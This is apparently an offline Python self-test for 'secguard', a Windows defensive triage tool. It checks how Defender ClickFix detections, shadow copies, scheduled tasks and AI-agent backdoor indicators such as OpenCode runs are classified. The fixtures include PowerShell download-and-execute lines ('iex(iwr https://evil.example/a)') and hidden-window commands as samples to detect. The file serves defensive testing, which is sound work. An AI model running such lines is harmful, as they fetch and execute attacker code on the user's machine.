# -*- coding: utf-8 -*-
"""1.4.0 自動分診的離線測試：不讀任何真實設定、不連網、任何作業系統都能跑。
  python selftest_triage.py
要測別份引擎（同一套邏輯的另一個副本）：設環境變數 SECGUARD_MODULE=<那份 .py 的路徑>"""
import base64, importlib.util, os, re, sys, time

path = os.environ.get('SECGUARD_MODULE') or os.path.join(os.path.dirname(os.path.abspath(__file__)), 'secguard.py')
spec = importlib.util.spec_from_file_location('sg', path)
S = importlib.util.module_from_spec(spec); spec.loader.exec_module(S)
OWN = re.compile(r'(?i)^(D:\\Work\\)')      # 測試用的「自家資料夾」
enc = lambda t: base64.b64encode(t.encode('utf-16-le')).decode()
PFX = "$OutputEncoding = [System.Text.Encoding]::UTF8; [Console]::OutputEncoding = [System.Text.Encoding]::UTF8; "
own = PFX + "$g='D:\\Work\\tmp\\in'; Copy-Item 'D:\\Work\\proj\\poster.jpg' \"$g\\p.jpg\" -Force; Start-Process python -ArgumentList 'D:\\Work\\tmp\\srv.py','8768'"
evil = "$u='https://x.example/v';iex(iwr $u -UseBasicParsing)"
fake = PFX + "iex(iwr https://evil.example/a)"
outside = PFX + "Copy-Item 'C:\\Users\\Public\\a.exe' 'D:\\Work\\a.exe'"
now = time.strftime('%Y-%m-%d %H:%M:%S')


def ev(i, cmd, t='2026-01-02 21:33:38', **kw):
    e = {'id': i, 'rec': 100 + i, 'time': t, 'threat': 'Trojan:Win32/ClickFix.X!MTB', 'det': '{X}', 'action': '3' if i == 1117 else '9', 'err': '0x00000000',
         'path': 'CmdLine:_C:\\Program Files\\PowerShell\\7\\pwsh.exe -NoProfile -EncodedCommand ' + enc(cmd)}
    e.update(kw)
    return e


T = lambda evs: S.triage_defender(evs, OWN)
CASES = [
    ('解碼 EncodedCommand', S.decode_enc('pwsh -EncodedCommand ' + enc(own))[:15], '$OutputEncoding'),
    ('解碼：事件紀錄把指令切斷也不當掉', S.decode_enc('x -enc ' + enc(own)[:51])[:8], '$OutputE'),
    ('自家 AI 工具的指令＋Defender 已擋下 → 判定誤判（只記錄）', (T([ev(1116, own), ev(1117, own)])['verdict'], T([ev(1116, own), ev(1117, own)])['level']), ('own_fp', 'info')),
    ('沒設定自家資料夾 → 不會判成誤判', S.triage_defender([ev(1116, own), ev(1117, own)])['verdict'], 'blocked'),
    ('真 ClickFix＋已擋下（剛發生）→ 警報', (T([ev(1116, evil, now), ev(1117, evil, now)])['verdict'], T([ev(1116, evil, now), ev(1117, evil, now)])['level']), ('blocked', 'alert')),
    ('真 ClickFix＋已擋下（超過 72 小時）→ 注意', T([ev(1116, evil), ev(1117, evil)])['level'], 'warn'),
    ('冒用 AI 工具開頭但會下載執行 → 不算誤判', T([ev(1116, fake), ev(1117, fake)])['verdict'], 'blocked'),
    ('AI 工具開頭但用到自家以外的路徑 → 不算誤判', T([ev(1116, outside), ev(1117, outside)])['verdict'], 'blocked'),
    ('只有偵測、沒有處理成功的紀錄 → 警報', (T([ev(1116, own)])['verdict'], T([ev(1116, own)])['level']), ('active', 'alert')),
    ('處理失敗（1118）→ 警報', T([ev(1116, own), ev(1118, own)])['verdict'], 'active'),
    ('陰影複製：Windows 自己建的', S.triage_shadows(['2026-01-02 05:10'], [{'id': 8231, 'time': '2026-01-02 05:10:46', 'proc': 'taskhostw.exe'}]), (['2026-01-02 05:10 ← taskhostw.exe'], [], [])),
    ('陰影複製：系統還原點', S.triage_shadows(['2026-01-02 05:10'], [{'id': 8194, 'time': '2026-01-02 05:11:00', 'proc': ''}])[0] != [], True),
    ('陰影複製：腳本建的 → 抓出來', S.triage_shadows(['2026-01-02 05:10'], [{'id': 8231, 'time': '2026-01-02 05:11:00', 'proc': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe'}])[1] != [], True),
    ('陰影複製：查不到是誰', S.triage_shadows(['2026-01-02 05:10'], [])[2], ['2026-01-02 05:10']),
    ('AI 代理後門：同名排程（PDFViewerMaintenance）', any(re.search(p, '\\PDFViewerMaintenance powershell run-ai.ps1') for p, _ in S.AGENT_IOC), True),
    ('AI 代理後門：OpenCode 被排成自動執行', any(re.search(p, 'C:\\Users\\x\\opencode.exe run prompt.md') for p, _ in S.AGENT_ABUSE), True),
    ('AI 代理：一般指令不誤報', any(re.search(p, 'C:\\Program Files\\Git\\bin\\git.exe fetch') for p, _ in S.AGENT_ABUSE + S.AGENT_IOC), False),
    ('大廠簽章＋裝在系統資料夾才算可信', bool(S.TRUSTED_SIGNERS.search('NVIDIA Corporation') and S.SAFE_DIR.search('"C:\\Program Files\\NVIDIA Corporation\\x.exe" -d')), True),
    ('大廠簽章但執行檔在使用者資料夾 → 不算', bool(S.SAFE_DIR.search('C:\\Users\\me\\AppData\\Local\\Temp\\chrome.exe')), False),
]
# 1.5.0 觀察名單＋排程標記（用最小的假資料跑整個 analyse，連帶驗證判斷流程不會當掉）
_T = {'key': '\\Foo Startup', 'state': 'Ready', 'act': 'C:\\Program Files (x86)\\Foo\\foo.exe --auto', 'sig': 'Valid|CN="Foo Ltd", O=Foo', 'rl': 'Highest'}
_NV = {'key': '\\NvCheck', 'state': 'Ready', 'act': '"C:\\Program Files\\NVIDIA Corporation\\nv.exe" -d', 'sig': 'Valid|NVIDIA Corporation', 'rl': 'Limited'}
_OC = {'key': '\\Helper', 'state': 'Ready', 'act': 'C:\\Users\\x\\opencode.exe run prompt.md', 'sig': 'NoFile|', 'rl': 'Limited'}


def _run(tasks, watch=None, obs=None):
    base = {'created': '2020-01-01 00:00:00', 'snap': {'tasks': [], 'autostart': []}}
    if watch:
        base['watch'] = {'tasks': {watch: {'since': '2026-01-01 00:00:00', 'note': 'test'}}}
        if obs:
            base['watch']['tasks'][watch]['obs'] = obs
    F, _ = S.analyse({'tasks': tasks, 'autostart': [], 'proxy': {}}, base)
    return sorted((f['id'].split('_')[0] + ('_changed' if 'changed' in f['id'] and f['id'].startswith('watch') else ''), f['level'], bool(f.get('noscore'))) for f in F if f['cat'] == 'tasks')


_OBS = {'act': _T['act'], 'sig': _T['sig'], 'rl': 'Highest'}
CASES += [
    ('排程：別家簽章、最高權限的新排程 → 注意', _run([_T]), [('changed', 'warn', False)]),
    ('排程：大廠簽章且裝在系統資料夾 → 自動記入基準（不扣分）', _run([_NV]), [('changed', 'info', True)]),
    ('排程：OpenCode 被排成自動執行 → 警報', _run([_OC])[0][1], 'alert'),
    ('觀察名單：列入觀察後只列出、不扣分', _run([_T], '\\Foo Startup'), [('watch', 'info', True)]),
    ('觀察名單：沒變化維持不扣分', _run([_T], '\\Foo Startup', _OBS), [('watch', 'info', True)]),
    ('觀察名單：指令變了 → 提醒', _run([dict(_T, act='powershell -w hidden -c x')], '\\Foo Startup', _OBS), [('watch_changed', 'warn', False)]),
    ('觀察名單：簽章失效 → 提醒', _run([dict(_T, sig='HashMismatch|')], '\\Foo Startup', _OBS), [('watch_changed', 'warn', False)]),
]


def _kept(task):      # 1.5.1 已決定保留：不扣分、標記 kept（總狀態不再列待辦），有變化照樣提醒
    base = {'created': '2020-01-01 00:00:00', 'snap': {'tasks': [], 'autostart': []},
            'watch': {'tasks': {'\\Foo Startup': {'since': '2026-01-01 00:00:00', 'keep': True, 'decided': '2026-01-02 00:00:00', 'obs': _OBS}}}}
    F, _ = S.analyse({'tasks': [task], 'autostart': [], 'proxy': {}}, base)
    return [(f['level'], bool(f.get('noscore')), bool(f.get('kept')), f['title'][:5]) for f in F if f['cat'] == 'tasks']


_PV = ['\\Old|me|C:\\Users\\x\\py.exe', '\\Old|me|E:\\w\\a.py', '\\Live|me|D:\\Work\\b.vbs']
_pt = S._priv_tasks(_PV, [{'key': '\\Old', 'state': 'Disabled'}, {'key': '\\Live', 'state': 'Ready'}])
CASES += [
    ('已決定保留：沒變化 → 不扣分、不列待辦', _kept(_T), [('info', True, True, '已保留、持')]),
    ('已決定保留：指令變了 → 照樣提醒', _kept(dict(_T, act='cmd /c evil.bat')), [('warn', False, True, '保留的項目')]),
    ('高權限排程：同一排程多個檔案算一筆、已停用另外標出', _pt[0], '1 個高權限排程執行的檔案放在一般程式改得到的位置（另有 1 個已停用）'),
    ('高權限排程：明細把在用的排前面', _pt[1].split('\n')[0].startswith('Live：') and 'Old（已停用）：' in _pt[1], True),
    ('高權限排程：只剩已停用的 → 換標題', S._priv_tasks(_PV[:2], [{'key': '\\Old', 'state': 'Disabled'}])[0], '1 個已停用的高權限排程指向一般程式改得到的檔案'),
    ('高權限排程：沒有資料 → 不產生發現', S._priv_tasks([], []), None),
]
fail = 0
for name, got, want in CASES:
    ok = got == want
    fail += not ok
    print('PASS' if ok else 'FAIL', name, '->', got)
print('%d/%d 通過' % (len(CASES) - fail, len(CASES)))
sys.exit(1 if fail else 0)
